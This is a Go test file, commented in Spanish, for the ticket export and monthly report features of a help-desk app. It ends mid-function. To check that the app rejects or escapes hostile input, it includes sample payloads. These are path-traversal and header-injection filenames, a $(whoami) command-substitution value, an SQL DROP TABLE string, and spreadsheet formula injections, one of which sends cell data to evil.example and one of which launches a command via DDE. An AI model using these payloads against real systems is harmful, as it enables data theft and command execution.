package app

import (
	"archive/zip"
	"bytes"
	"encoding/csv"
	"encoding/json"
	"fmt"
	"io"
	"mime"
	"net/http"
	"net/url"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"ticketflow/internal/testutil"
)

// ---------- Utilidades ----------

// raw envía una petición GET con token Bearer y devuelve la respuesta completa.
func (a *testApp) raw(path, token string) (*http.Response, []byte) {
	a.t.Helper()
	req, _ := http.NewRequest("GET", a.srv.URL+path, nil)
	if token != "" {
		req.Header.Set("Authorization", "Bearer "+token)
	}
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		a.t.Fatal(err)
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(resp.Body)
	if err != nil {
		a.t.Fatalf("GET %s: error al leer el cuerpo (estado %d, %d bytes leídos): %v", path, resp.StatusCode, len(body), err)
	}
	if n := resp.ContentLength; n >= 0 && int(n) != len(body) {
		a.t.Fatalf("GET %s: el cuerpo tiene %d bytes y Content-Length indica %d", path, len(body), n)
	}
	return resp, body
}

func csvRows(t *testing.T, body []byte) [][]string {
	t.Helper()
	if !bytes.HasPrefix(body, []byte("\xEF\xBB\xBF")) {
		t.Fatalf("el CSV debe empezar por el BOM UTF-8: %q", body[:min(len(body), 20)])
	}
	rows, err := csv.NewReader(bytes.NewReader(bytes.TrimPrefix(body, []byte("\xEF\xBB\xBF")))).ReadAll()
	if err != nil {
		t.Fatalf("CSV no válido: %v", err)
	}
	return rows
}

// csvIDs devuelve los identificadores de la primera columna, sin la cabecera.
func csvIDs(t *testing.T, body []byte) []int {
	t.Helper()
	var ids []int
	for _, r := range csvRows(t, body)[1:] {
		n, err := strconv.Atoi(r[0])
		if err != nil {
			t.Fatalf("identificador no numérico %q", r[0])
		}
		ids = append(ids, n)
	}
	return ids
}

func zipFiles(t *testing.T, body []byte) map[string][]byte {
	t.Helper()
	zr, err := zip.NewReader(bytes.NewReader(body), int64(len(body)))
	if err != nil {
		t.Fatalf("ZIP no válido: %v", err)
	}
	files := map[string][]byte{}
	for _, f := range zr.File {
		rc, err := f.Open()
		if err != nil {
			t.Fatal(err)
		}
		files[f.Name], _ = io.ReadAll(rc)
		rc.Close()
	}
	return files
}

// downloadName devuelve el nombre de archivo de la cabecera Content-Disposition.
func downloadName(t *testing.T, resp *http.Response) string {
	t.Helper()
	disp, params, err := mime.ParseMediaType(resp.Header.Get("Content-Disposition"))
	if err != nil || disp != "attachment" {
		t.Fatalf("Content-Disposition no válido: %q (%v)", resp.Header.Get("Content-Disposition"), err)
	}
	return params["filename"]
}

// Títulos de los fixtures que caben enteros en la columna del PDF.
const (
	tVPN      = "No puedo conectarme a la VPN"        // 1, creado por el cliente
	tPrinter  = "Impresora de planta 2 atascada"      // 2, cliente
	tLaptop   = "Portátil con la pantalla rota"       // 8, cliente
	tMail     = "El correo no sincroniza en el móvil" // 7, agente
	tNewHire  = "Alta de nuevo empleado: Óscar Núñez" // 6, administrador
	tServer   = "Servidor de archivos sin espacio"    // 9, Globex
	tBackup   = "Copia de seguridad fallida"          // 11, Globex
	tFinanzas = "Acceso a la carpeta compartida de Finanzas"
)

// ---------- Exportación de tickets ----------

func TestExportCSVRespectsVisibilityOfEachRole(t *testing.T) {
	a := newTestApp(t, testConfig())
	cases := []struct {
		name string
		who  cred
		want []int
	}{
		{"administrador global", global, []int{1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12}},
		{"administrador de Acme", acmeAdmin, []int{1, 2, 3, 4, 5, 6, 7, 8}},
		{"agente de Acme", acmeAgent, []int{1, 2, 3, 4, 5, 6, 7, 8}},
		{"cliente de Acme", acmeCustomer, []int{1, 2, 4, 5, 8}},
		{"administrador de Globex", globexAdmin, []int{9, 10, 11, 12}},
		{"cliente de Globex", globexCustomer, []int{9, 10}},
	}
	for _, c := range cases {
		tok := a.token(c.who)
		resp, body := a.raw("/api/v1/tickets/export", tok)
		if resp.StatusCode != 200 {
			t.Errorf("%s: estado %d: %s", c.name, resp.StatusCode, body)
			continue
		}
		if got := csvIDs(t, body); !sameInts(got, c.want) {
			t.Errorf("%s: el CSV contiene %v, se esperaba %v", c.name, got, c.want)
		}
		// Es exactamente lo que ve en el listado.
		if listed, _ := a.ticketIDs(tok, "limit=200"); !sameInts(listed, c.want) {
			t.Errorf("%s: el listado contiene %v", c.name, listed)
		}
	}
}

func TestExportUsesTheSameSearchRulesAsTheList(t *testing.T) {
	a := newTestApp(t, testConfig())
	admin := a.token(acmeAdmin)
	agentID := a.userID(admin, acmeID, acmeAgent.email)
	queries := []string{
		"", "q=vpn", "q=VPN+conectarme", "q=FACTURACIÓN", "q=correo", "q=%25", "q=nada-que-coincida",
		"status=open", "status=open,closed", "status=in_progress&status=on_hold",
		"priority=urgent", "priority=high,low", "category=SOFTWARE", "category=hardware",
		"tag=vpn", "tag=permisos&tag=finanzas", "tag=PRODUCCIÓN", "tag=permisos,vpn",
		"assignee_id=none", fmt.Sprintf("assignee_id=%d", agentID),
		"created_from=2025-02-01&created_to=2025-02-10", "created_from=2025-02-10T09:00:01Z", "created_to=2025-01-12", "updated_from=2025-03-01",
		"created_from=2026-01-01",
		"sort=title", "sort=title&dir=desc", "sort=priority&dir=desc", "sort=priority", "sort=status", "sort=category", "sort=assignee_id", "sort=creator_id&dir=desc", "dir=asc",
		fmt.Sprintf("status=in_progress&priority=urgent&category=software&tag=producción&q=portal&assignee_id=%d", a.userID(admin, acmeID, acmeAdmin.email)),
	}
	for _, q := range queries {
		listed, _ := a.ticketIDs(admin, q+"&limit=200")
		for _, format := range []string{"csv", "zip"} {
			resp, body := a.raw("/api/v1/tickets/export?format="+format+"&"+q, admin)
			if resp.StatusCode != 200 {
				t.Errorf("?%s (%s): estado %d: %s", q, format, resp.StatusCode, body)
				continue
			}
			if format == "zip" {
				body = zipFiles(t, body)["tickets-"+time.Now().UTC().Format("2006-01-02")+".csv"]
			}
			// Mismos tickets y en el mismo orden que el listado.
			if got := csvIDs(t, body); !slices.Equal(got, listed) {
				t.Errorf("?%s (%s): exportación %v, listado %v", q, format, got, listed)
			}
		}
	}
}

func TestExportCSVContent(t *testing.T) {
	a := newTestApp(t, testConfig())
	resp, body := a.raw("/api/v1/tickets/export?q=portal+facturaci%C3%B3n", a.token(acmeAdmin))
	if resp.StatusCode != 200 || resp.Header.Get("Content-Type") != "text/csv; charset=utf-8" {
		t.Fatalf("estado %d, tipo %q", resp.StatusCode, resp.Header.Get("Content-Type"))
	}
	rows := csvRows(t, body)
	wantHeader := []string{"id", "organization", "title", "description", "status", "priority", "category", "tags", "creator", "assignee", "created_at", "updated_at"}
	if len(rows) != 2 || !slices.Equal(rows[0], wantHeader) {
		t.Fatalf("filas: %q", rows)
	}
	want := []string{
		"4", "Acme Soporte", "Error 500 en el portal de facturación",
		"Al emitir una factura con más de 50 líneas el portal devuelve un error 500. Afecta a producción.",
		"in_progress", "urgent", "software", "facturación;producción", "Carlos Cliente", "Oscar Administrador de Organización",
		"2025-02-01T14:45:00Z", "2025-02-01T14:45:00Z",
	}
	if !slices.Equal(rows[1], want) {
		t.Errorf("fila:\n got %q\nwant %q", rows[1], want)
	}
	// Sin agente, el campo queda vacío.
	_, body = a.raw("/api/v1/tickets/export?q=VPN", a.token(acmeAdmin))
	if r := csvRows(t, body)[1]; r[9] != "" || r[7] != "remoto;vpn" {
		t.Errorf("sin agente: %q", r)
	}
	if cd := downloadName(t, resp); !regexp.MustCompile(`^tickets-\d{4}-\d{2}-\d{2}\.csv$`).MatchString(cd) {
		t.Errorf("nombre por defecto: %q", cd)
	}
}

func TestExportPDFSummary(t *testing.T) {
	a := newTestApp(t, testConfig())
	resp, body := a.raw("/api/v1/tickets/export?format=pdf&sort=id", a.token(acmeAdmin))
	if resp.StatusCode != 200 || resp.Header.Get("Content-Type") != "application/pdf" {
		t.Fatalf("estado %d, tipo %q", resp.StatusCode, resp.Header.Get("Content-Type"))
	}
	testutil.CheckPDF(t, body)
	text := testutil.PDFText(t, body)
	for _, want := range []string{
		"Resumen de tickets", "8 ticket(s)", "por Oscar Administrador de Organización", "Título", "Estado", "Prioridad", "Fecha",
		tVPN, "Abierto", "Alta", "10/01/2025",
		tPrinter, "En progreso", "Baja", "12/01/2025",
		tNewHire, "Cerrado", "Media", "10/02/2025",
		tLaptop, "05/03/2025", "Urgente", "En espera", "Resuelto",
		"TicketFlow · Página 1 de 1",
	} {
		if !strings.Contains(text, want) {
			t.Errorf("falta %q en el PDF:\n%s", want, text)
		}
	}
	// Es un resumen: no lleva descripciones ni datos de otras organizaciones.
	for _, notWant := range []string{"Desde esta mañana", "Servidor de archivos", "Copia de seguridad", "Globex"} {
		if strings.Contains(text, notWant) {
			t.Errorf("no debe aparecer %q", notWant)
		}
	}
	// El orden de las filas sigue a la búsqueda.
	if strings.Index(text, tVPN) > strings.Index(text, tPrinter) {
		t.Error("con sort=id el ticket 1 va antes que el 2")
	}
	_, body = a.raw("/api/v1/tickets/export?format=pdf&sort=id&dir=desc", a.token(acmeAdmin))
	if text = testutil.PDFText(t, body); strings.Index(text, tVPN) < strings.Index(text, tPrinter) {
		t.Error("con dir=desc el ticket 2 va antes que el 1")
	}
	if got := downloadName(t, resp); !strings.HasSuffix(got, ".pdf") {
		t.Errorf("nombre: %q", got)
	}
}

func TestExportZIPContainsCSVAndPDF(t *testing.T) {
	a := newTestApp(t, testConfig())
	resp, body := a.raw("/api/v1/tickets/export?format=zip&filename=Paquete+de+marzo&priority=high,low", a.token(acmeAdmin))
	if resp.StatusCode != 200 || resp.Header.Get("Content-Type") != "application/zip" || downloadName(t, resp) != "Paquete de marzo.zip" {
		t.Fatalf("estado %d, tipo %q, nombre %q", resp.StatusCode, resp.Header.Get("Content-Type"), resp.Header.Get("Content-Disposition"))
	}
	files := zipFiles(t, body)
	if len(files) != 2 || files["Paquete de marzo.csv"] == nil || files["Paquete de marzo.pdf"] == nil {
		t.Fatalf("entradas del ZIP: %v", slices.Collect(func(yield func(string) bool) {
			for k := range files {
				if !yield(k) {
					return
				}
			}
		}))
	}
	if got := csvIDs(t, files["Paquete de marzo.csv"]); !sameInts(got, []int{1, 2, 7, 8}) {
		t.Errorf("CSV del ZIP: %v", got)
	}
	testutil.CheckPDF(t, files["Paquete de marzo.pdf"])
	text := testutil.PDFText(t, files["Paquete de marzo.pdf"])
	for _, want := range []string{tVPN, tPrinter, tMail, tLaptop, "4 ticket(s)"} {
		if !strings.Contains(text, want) {
			t.Errorf("falta %q en el PDF del ZIP", want)
		}
	}
	if strings.Contains(text, tNewHire) {
		t.Error("el PDF del ZIP aplica la misma búsqueda (prioridad alta o baja)")
	}
}

func TestExportFileNameChoices(t *testing.T) {
	a := newTestApp(t, testConfig())
	tok := a.token(acmeAdmin)
	cases := []struct {
		query string
		want  string
	}{
		{"format=csv&filename=informe", "informe.csv"},
		{"format=pdf&filename=informe", "informe.pdf"},
		{"format=zip&filename=informe", "informe.zip"},
		{"format=csv&filename=informe.csv", "informe.csv"},
		{"format=pdf&filename=INFORME.PDF", "INFORME.pdf"},
		{"format=csv&filename=Resumen+de+marzo+2025", "Resumen de marzo 2025.csv"},
		{"format=csv&filename=" + url.QueryEscape("Año ñandú"), "Año ñandú.csv"},
		{"format=csv&filename=" + url.QueryEscape("日本語の報告"), "日本語の報告.csv"},
		{"format=csv&filename=v1.2_final-ok", "v1.2_final-ok.csv"},
		{"format=csv&filename=++informe++", "informe.csv"},
	}
	for _, c := range cases {
		resp, body := a.raw("/api/v1/tickets/export?"+c.query, tok)
		if resp.StatusCode != 200 {
			t.Errorf("?%s: estado %d: %s", c.query, resp.StatusCode, body)
			continue
		}
		if got := downloadName(t, resp); got != c.want {
			t.Errorf("?%s: nombre %q, se esperaba %q", c.query, got, c.want)
		}
		if strings.ContainsAny(resp.Header.Get("Content-Disposition"), "\r\n") {
			t.Errorf("?%s: cabecera con salto de línea", c.query)
		}
	}
	// Sin nombre o con el nombre en blanco se usa el nombre por defecto.
	for _, q := range []string{"", "filename=", "filename=%20%20"} {
		resp, _ := a.raw("/api/v1/tickets/export?"+q, tok)
		if got := downloadName(t, resp); !strings.HasPrefix(got, "tickets-") {
			t.Errorf("?%s: nombre por defecto %q", q, got)
		}
	}
}

func TestExportRejectsUnsafeFileNamesAndFormats(t *testing.T) {
	a := newTestApp(t, testConfig())
	tok := a.token(acmeAdmin)
	bad := []string{
		"filename=../../etc/passwd", "filename=..%2F..%2Fetc%2Fpasswd", "filename=a/b", "filename=a%5Cb", "filename=C:%5Cx", "filename=%2Fabsoluto",
		"filename=a%0D%0ASet-Cookie:+x=1", "filename=a%0AX-Evil:+1", "filename=a%00b", "filename=a%22%3B+filename%3D%22evil.exe",
		"filename=.htaccess", "filename=termina.", "filename=a..b", "filename=CON", "filename=nul", "filename=COM1.txt",
		"filename=" + strings.Repeat("a", 101), "filename=emoji%F0%9F%98%80", "filename=%24%28whoami%29", "filename=a%3Bb", "filename=a%3Cb",
		"format=exe", "format=xlsx", "format=csv,pdf", "format=%2E%2E", "format=csv&format=pdf", "filename=a&filename=b",
	}
	for _, q := range bad {
		resp, body := a.raw("/api/v1/tickets/export?"+q, tok)
		if resp.StatusCode != http.StatusBadRequest || errCode(t, body) != "invalid_query" {
			t.Errorf("?%s: estado %d (%s)", q, resp.StatusCode, body)
		}
		if resp.Header.Get("Content-Disposition") != "" {
			t.Errorf("?%s: un error no debe ser una descarga", q)
		}
		resp, _ = a.raw("/api/v1/reports/monthly/export?month=2025-02&"+q, tok)
		if resp.StatusCode != http.StatusBadRequest {
			t.Errorf("informe ?%s: estado %d", q, resp.StatusCode)
		}
	}
	// El error indica qué parámetro falla.
	_, body := a.raw("/api/v1/tickets/export?filename=../x", tok)
	if !strings.Contains(string(body), `"filename"`) {
		t.Errorf("el error debe nombrar el parámetro: %s", body)
	}
}

func TestExportRejectsInvalidQueries(t *testing.T) {
	a := newTestApp(t, testConfig())
	tok := a.token(acmeAdmin)
	for _, q := range []string{"sort=password_hash", "sort=id%3BDROP+TABLE+tickets", "dir=up", "status=nope", "priority=critical", "foo=bar",
		"created_from=ayer", "created_from=2025-03-01&created_to=2025-01-01", "tag=dos+palabras", "assignee_id=abc", "q=a&q=b",
		"limit=10", "offset=5", "limit=1&offset=1"} {
		resp, body := a.raw("/api/v1/tickets/export?"+q, tok)
		if resp.StatusCode != http.StatusBadRequest || errCode(t, body) != "invalid_query" {
			t.Errorf("?%s: estado %d (%s)", q, resp.StatusCode, body)
		}
	}
	if _, total := a.ticketIDs(tok, ""); total != 8 {
		t.Errorf("los intentos de inyección no deben alterar los datos: %d", total)
	}
}

func TestExportPDFAndCSVRespectVisibilityForCustomers(t *testing.T) {
	a := newTestApp(t, testConfig())
	cust := a.token(acmeCustomer)
	foreign := []string{tMail, tNewHire, tFinanzas, tServer, tBackup, "Globex", "Servidor de archivos"}

	_, csvBody := a.raw("/api/v1/tickets/export", cust)
	_, pdfBody := a.raw("/api/v1/tickets/export?format=pdf", cust)
	_, zipBody := a.raw("/api/v1/tickets/export?format=zip", cust)
	files := zipFiles(t, zipBody)
	var zipCSV, zipPDF []byte
	for name, data := range files {
		if strings.HasSuffix(name, ".csv") {
			zipCSV = data
		} else {
			zipPDF = data
		}
	}
	docs := map[string]string{
		"CSV": string(csvBody), "PDF": testutil.PDFText(t, pdfBody), "CSV del ZIP": string(zipCSV), "PDF del ZIP": testutil.PDFText(t, zipPDF),
	}
	for name, content := range docs {
		for _, f := range foreign {
			if strings.Contains(content, f) {
				t.Errorf("%s: el cliente ve «%s», que no es suyo", name, f)
			}
		}
		for _, own := range []string{tVPN, tPrinter, tLaptop} {
			if !strings.Contains(content, own) {
				t.Errorf("%s: falta su ticket «%s»", name, own)
			}
		}
	}
	// La búsqueda no ayuda a llegar a lo ajeno, ni siquiera por texto exacto.
	for _, q := range []string{"q=correo", "q=carpeta", "tag=finanzas", "category=accesos", "q=" + url.QueryEscape("Óscar")} {
		_, body := a.raw("/api/v1/tickets/export?"+q, cust)
		if ids := csvIDs(t, body); len(ids) != 0 {
			t.Errorf("?%s: el cliente exportó %v", q, ids)
		}
	}
	// Ni eligiendo la organización de otro.
	resp, body := a.raw(fmt.Sprintf("/api/v1/tickets/export?organization_id=%d", globexID), cust)
	expect(t, "organización ajena", resp.StatusCode, body, http.StatusNotFound, "not_found")
}

func TestExportAcrossOrganizations(t *testing.T) {
	a := newTestApp(t, testConfig())
	g, admin := a.token(global), a.token(acmeAdmin)

	_, body := a.raw(fmt.Sprintf("/api/v1/tickets/export?organization_id=%d", globexID), g)
	if ids := csvIDs(t, body); !sameInts(ids, []int{9, 10, 11, 12}) {
		t.Errorf("global en Globex: %v", ids)
	}
	_, body = a.raw("/api/v1/tickets/export?tag=vpn", g)
	if ids := csvIDs(t, body); !sameInts(ids, []int{1}) {
		t.Errorf("global con etiqueta: %v", ids)
	}
	resp, body := a.raw(fmt.Sprintf("/api/v1/tickets/export?organization_id=%d", globexID), admin)
	expect(t, "administrador de Acme pide Globex", resp.StatusCode, body, http.StatusNotFound, "not_found")
	resp, body = a.raw("/api/v1/tickets/export?format=pdf&organization_id=999", g)
	if resp.StatusCode != http.StatusOK {
		t.Errorf("una organización inexistente da una exportación vacía para el administrador global: %d %s", resp.StatusCode, body)
	}
	_, body = a.raw("/api/v1/tickets/export?format=pdf&organization_id=999", g)
	if text := testutil.PDFText(t, body); !strings.Contains(text, "0 ticket(s)") || !strings.Contains(text, "No hay tickets que coincidan") {
		t.Errorf("PDF vacío:\n%s", text)
	}
	resp, body = a.raw("/api/v1/tickets/export", "")
	expect(t, "sin token", resp.StatusCode, body, http.StatusUnauthorized, "missing_token")
}

func TestExportMaximumNumberOfTickets(t *testing.T) {
	cfg := testConfig()
	cfg.ExportMaxRows = 3
	a := newTestApp(t, cfg)
	admin, cust := a.token(acmeAdmin), a.token(acmeCustomer)

	for _, format := range []string{"csv", "pdf", "zip"} {
		resp, body := a.raw("/api/v1/tickets/export?format="+format, admin)
		expect(t, "8 tickets con máximo 3 ("+format+")", resp.StatusCode, body, http.StatusUnprocessableEntity, "export_too_large")
		if resp.Header.Get("Content-Disposition") != "" {
			t.Error("un error no debe ser una descarga")
		}
	}
	// Con exactamente el máximo, o menos, se exporta.
	for q, want := range map[string]int{"status=open": 3, "priority=urgent": 1, "q=nada": 0} {
		resp, body := a.raw("/api/v1/tickets/export?"+q, admin)
		if resp.StatusCode != 200 || len(csvIDs(t, body)) != want {
			t.Errorf("?%s: estado %d, se esperaban %d filas", q, resp.StatusCode, want)
		}
	}
	resp, body := a.raw("/api/v1/tickets/export?priority=medium", admin) // 3, 5 y 6
	if resp.StatusCode != 200 || len(csvIDs(t, body)) != 3 {
		t.Errorf("justo en el máximo: estado %d", resp.StatusCode)
	}
	resp, body = a.raw("/api/v1/tickets/export?status=open,in_progress", admin) // 5 tickets
	expect(t, "un ticket por encima", resp.StatusCode, body, http.StatusUnprocessableEntity, "export_too_large")
	// El máximo cuenta lo que ve cada usuario: un cliente con 5 tickets también lo supera.
	resp, body = a.raw("/api/v1/tickets/export", cust)
	expect(t, "cliente", resp.StatusCode, body, http.StatusUnprocessableEntity, "export_too_large")
	// El informe mensual es un resumen y no depende del máximo.
	if resp, _ := a.raw("/api/v1/reports/monthly/export?month=2025-02", admin); resp.StatusCode != 200 {
		t.Errorf("el informe mensual no tiene máximo de filas: %d", resp.StatusCode)
	}
}

func TestExportEscapesSpreadsheetFormulas(t *testing.T) {
	a := newTestApp(t, testConfig())
	cust := a.token(acmeCustomer)
	evil := `=HYPERLINK("http://evil.example/?x="&A1,"Pulsa aquí")`
	status, raw := a.api("POST", "/api/v1/tickets", cust, m{
		"title": evil, "description": "@SUM(1+1)*cmd|' /C calc'!A0", "category": "+cat", "tags": []string{"normal"},
	})
	if status != http.StatusCreated {
		t.Fatalf("crear: %d %s", status, raw)
	}
	id := int(decode(t, raw)["id"].(float64))

	// La API devuelve el texto tal cual: la protección es solo del CSV.
	_, tk := a.api("GET", a.tpath(id, ""), cust, nil)
	if decode(t, tk)["title"] != evil {
		t.Errorf("la API no debe alterar el título: %s", tk)
	}

	check := func(name string, body []byte) {
		t.Helper()
		for _, r := range csvRows(t, body)[1:] {
			if r[0] != strconv.Itoa(id) {
				continue
			}
			if r[2] != "'"+evil || r[3] != "'@SUM(1+1)*cmd|' /C calc'!A0" || r[6] != "'+cat" {
				t.Errorf("%s: celdas sin proteger: título %q, descripción %q, categoría %q", name, r[2], r[3], r[6])
			}
			return
		}
		t.Errorf("%s: no está el ticket %d", name, id)
	}
	for _, who := range []cred{acmeCustomer, acmeAdmin, global} {
		tok := a.token(who)
		_, body := a.raw("/api/v1/tickets/export", tok)
		check("CSV de "+who.email, body)
		_, zipBody := a.raw("/api/v1/tickets/export?format=zip&filename=x", tok)
		check("ZIP de "+who.email, zipFiles(t, zipBody)["x.csv"])
	}
	// En el CSV, ninguna celda de ninguna fila empieza por un carácter de fórmula.
	_, body := a.raw("/api/v1/tickets/export", a.token(global))
	for _, r := range csvRows(t, body)[1:] {
		for i, c := range r {
			if c != "" && strings.ContainsRune("=+-@\t\r", rune(c[0])) {
				t.Errorf("ticket %s: la celda %d empieza por un carácter de fórmula: %q", r[0], i, c)
			}
		}
	}
	// El PDF muestra el texto sin ejecutarlo.
	resp, pdf := a.raw("/api/v1/tickets/export?format=pdf&q=hyperlink", a.token(acmeAdmin))
	if text := testutil.PDFText(t, pdf); !strings.Contains(text, "=HYPERLINK") {
		t.Errorf("el PDF debe mostrar el título (estado %d, %d bytes):\n%s", resp.StatusCode, len(pdf), text)
	}
}

func TestExportKeepsUnicodeAndHandlesCharactersOutsideThePDFFont(t *testing.T) {
	a := newTestApp(t, testConfig())
	cust := a.token(acmeCustomer)
	status, raw := a.api("POST", "/api/v1/tickets", cust, m{"title": "Informe 日本語 😀 ñandú ¿Qué? Óscar (nuevo) \\", "description": "Cuerpo con 😀"})
	if status != http.StatusCreated {
		t.Fatalf("crear: %d %s", status, raw)
	}
	_, csvBody := a.raw("/api/v1/tickets/export?q=%C3%B1and%C3%BA", cust)
	if rows := csvRows(t, csvBody); len(rows) != 2 || rows[1][2] != "Informe 日本語 😀 ñandú ¿Qué? Óscar (nuevo) \\" {
		t.Errorf("el CSV conserva el texto original: %q", rows)
	}
	resp, pdf := a.raw("/api/v1/tickets/export?format=pdf&q=%C3%B1and%C3%BA", cust)
	if resp.StatusCode != 200 {
		t.Fatalf("PDF: estado %d: %s", resp.StatusCode, pdf)
	}
	if text := testutil.PDFText(t, pdf); !strings.Contains(text, "ñandú ¿Qué? Óscar (nuevo) \\") {
		t.Errorf("el PDF conserva lo que cabe en la fuente:\n%s", text)
	}
}

func TestExportDoesNotChangeData(t *testing.T) {
	a := newTestApp(t, testConfig())
	admin := a.token(acmeAdmin)
	_, before := a.api("GET", "/api/v1/tickets?limit=200&sort=id", admin, nil)
	for _, f := range []string{"csv", "pdf", "zip"} {
		a.raw("/api/v1/tickets/export?format="+f, admin)
		a.raw("/api/v1/reports/monthly/export?month=2025-02&format="+f, admin)
	}
	_, after := a.api("GET", "/api/v1/tickets?limit=200&sort=id", admin, nil)
	if !bytes.Equal(before, after) {
		t.Error("exportar no debe modificar ningún ticket")
	}
}

func TestExportsCanRunConcurrently(t *testing.T) {
	a := newTestApp(t, testConfig())
	tokens := []string{a.token(acmeAdmin), a.token(acmeCustomer), a.token(global), a.token(globexAgent)}
	var wg sync.WaitGroup
	errs := make(chan string, 64)
	for i := range 16 {
		wg.Add(1)
		go func() {
			defer wg.Done()
			format := []string{"csv", "pdf", "zip"}[i%3]
			path := "/api/v1/tickets/export?format=" + format
			if i%4 == 3 {
				path = "/api/v1/reports/monthly/export?month=2025-02&format=" + format
			}
			resp, body := a.raw(path, tokens[i%len(tokens)])
			if resp.StatusCode != 200 || len(body) == 0 {
				errs <- fmt.Sprintf("%s: estado %d", path, resp.StatusCode)
			}
		}()
	}
	wg.Wait()
	close(errs)
	for e := range errs {
		t.Error(e)
	}
}

func TestExportEventsAreLoggedWithoutSensitiveData(t *testing.T) {
	a := newTestApp(t, testConfig())
	tok := a.token(acmeAdmin)
	a.raw("/api/v1/tickets/export?q=consulta-privada&format=zip&filename=nombre-privado", tok)
	a.raw("/api/v1/reports/monthly/export?month=2025-02&filename=informe-privado", tok)
	logs := a.logs.String()
	for _, want := range []string{"exportación", "kind=tickets", "format=zip", "kind=monthly", "format=csv"} {
		if !strings.Contains(logs, want) {
			t.Errorf("falta %q en el log", want)
		}
	}
	for _, secret := range []string{"consulta-privada", "nombre-privado", "informe-privado", tVPN, tok} {
		if strings.Contains(logs, secret) {
			t.Errorf("el log contiene %q", secret)
		}
	}
}

// ---------- Informe mensual ----------

type monthlyRow struct {
	AgentID    *float64 `json:"agent_id"`
	AgentName  string   `json:"agent_name"`
	Open       int      `json:"open"`
	InProgress int      `json:"in_progress"`
	OnHold     int      `json:"on_hold"`
	Resolved   int      `json:"resolved"`
	Closed     int      `json:"closed"`
	Total      int      `json:"total"`
}

type monthlyReport struct {
	Month  string       `json:"month"`
	From   string       `json:"from"`
	To     string       `json:"to"`
	Agents []monthlyRow `json:"agents"`
	Totals monthlyRow   `json:"totals"`
}

func (a *testApp) monthly(token, query string) (int, monthlyReport, []byte) {
	a.t.Helper()
	resp, body := a.raw("/api/v1/reports/monthly?"+query, token)
	var r monthlyReport
	if resp.StatusCode == 200 {
		if err := json.Unmarshal(body, &r); err != nil {
			a.t.Fatalf("JSON no válido: %v: %s", err, body)
		}
	}
	return resp.StatusCode, r, body
}

const (
	nAlicia = "Alicia Agente de Soporte"
	nOscar  = "Oscar Administrador de Organización"
	nAndres = "Andrés Agente de Globex"
	nOlga   = "Olga Administradora de Globex"
)

func rowNamed(r monthlyReport, name string) *monthlyRow {
	for i := range r.Agents {
		if r.Agents[i].AgentName == name && r.Agents[i].AgentID != nil {
			return &r.Agents[i]
		}
	}
	return nil
}

func unassignedRow(r monthlyReport) *monthlyRow {
	for i := range r.Agents {
		if r.Agents[i].AgentID == nil {
			return &r.Agents[i]
		}
	}
	return nil
}

func TestMonthlyReportFromFixtures(t *testing.T) {
	a := newTestApp(t, testConfig())
	admin := a.token(acmeAdmin)

	// Febrero de 2025 en Acme: tickets 4 (en progreso, Oscar), 5 (resuelto, Alicia) y 6 (cerrado, Alicia).
	status, r, raw := a.monthly(admin, "month=2025-02")
	if status != 200 {
		t.Fatalf("estado %d: %s", status, raw)
	}
	if r.Month != "2025-02" || r.From != "2025-02-01T00:00:00Z" || r.To != "2025-02-28T23:59:59Z" {
		t.Errorf("periodo: %+v", r)
	}
	if len(r.Agents) != 2 || r.Agents[0].AgentName != nAlicia || r.Agents[1].AgentName != nOscar {
		t.Fatalf("filas (por nombre): %+v", r.Agents)
	}
	if alicia := r.Agents[0]; alicia.Open != 0 || alicia.Resolved != 1 || alicia.Closed != 1 || alicia.Total != 2 || alicia.AgentID == nil {
		t.Errorf("Alicia: %+v", alicia)
	}
	if oscar := r.Agents[1]; oscar.InProgress != 1 || oscar.Total != 1 || oscar.Open != 0 || oscar.Closed != 0 {
		t.Errorf("Oscar: %+v", oscar)
	}
	if r.Totals != (monthlyRow{InProgress: 1, Resolved: 1, Closed: 1, Total: 3}) {
		t.Errorf("totales: %+v", r.Totals)
	}
	if unassignedRow(r) != nil {
		t.Error("en febrero no hay tickets sin agente")
	}

	// Enero: 1 (abierto, sin agente), 2 (en progreso, Alicia) y 3 (en espera, Alicia).
	_, r, _ = a.monthly(admin, "month=2025-01")
	if len(r.Agents) != 2 || r.Agents[0].AgentName != nAlicia || r.Agents[1].AgentID != nil {
		t.Fatalf("enero: %+v", r.Agents)
	}
	if alicia := r.Agents[0]; alicia.InProgress != 1 || alicia.OnHold != 1 || alicia.Total != 2 {
		t.Errorf("Alicia en enero: %+v", alicia)
	}
	if none := r.Agents[1]; none.Open != 1 || none.Total != 1 || none.AgentName != "" {
		t.Errorf("sin agente en enero: %+v", none)
	}
	if r.Totals != (monthlyRow{Open: 1, InProgress: 1, OnHold: 1, Total: 3}) {
		t.Errorf("totales de enero: %+v", r.Totals)
	}

	// Marzo: 7 y 8, abiertos y sin agente.
	_, r, _ = a.monthly(admin, "month=2025-03")
	if len(r.Agents) != 1 || r.Agents[0].AgentID != nil || r.Agents[0].Open != 2 || r.Totals.Total != 2 {
		t.Errorf("marzo: %+v", r)
	}

	// Un mes sin tickets.
	status, r, raw = a.monthly(admin, "month=2024-06")
	if status != 200 || len(r.Agents) != 0 || r.Totals.Total != 0 || !strings.Contains(string(raw), `"agents":[]`) {
		t.Errorf("mes vacío: %d %s", status, raw)
	}
}

func TestMonthlyReportRespectsVisibilityOfEachRole(t *testing.T) {
	a := newTestApp(t, testConfig())
	g := a.token(global)

	// El administrador global suma todas las organizaciones: enero con Acme (1, 2, 3) y Globex (9).
	_, r, _ := a.monthly(g, "month=2025-01")
	if r.Totals != (monthlyRow{Open: 2, InProgress: 1, OnHold: 1, Total: 4}) || len(r.Agents) != 3 ||
		r.Agents[0].AgentName != nAlicia || r.Agents[1].AgentName != nAndres || r.Agents[2].AgentID != nil {
		t.Errorf("global en enero: %+v", r)
	}
	// Acotado a una organización.
	_, r, _ = a.monthly(g, fmt.Sprintf("month=2025-02&organization_id=%d", globexID))
	if len(r.Agents) != 1 || r.Agents[0].AgentName != nOlga || r.Agents[0].InProgress != 1 || r.Totals.Total != 1 {
		t.Errorf("global en Globex en febrero: %+v", r)
	}
	_, r, _ = a.monthly(g, fmt.Sprintf("month=2025-03&organization_id=%d", globexID))
	if r.Totals != (monthlyRow{Open: 1, Resolved: 1, Total: 2}) || rowNamed(r, nAndres) == nil || rowNamed(r, nAndres).Resolved != 1 {
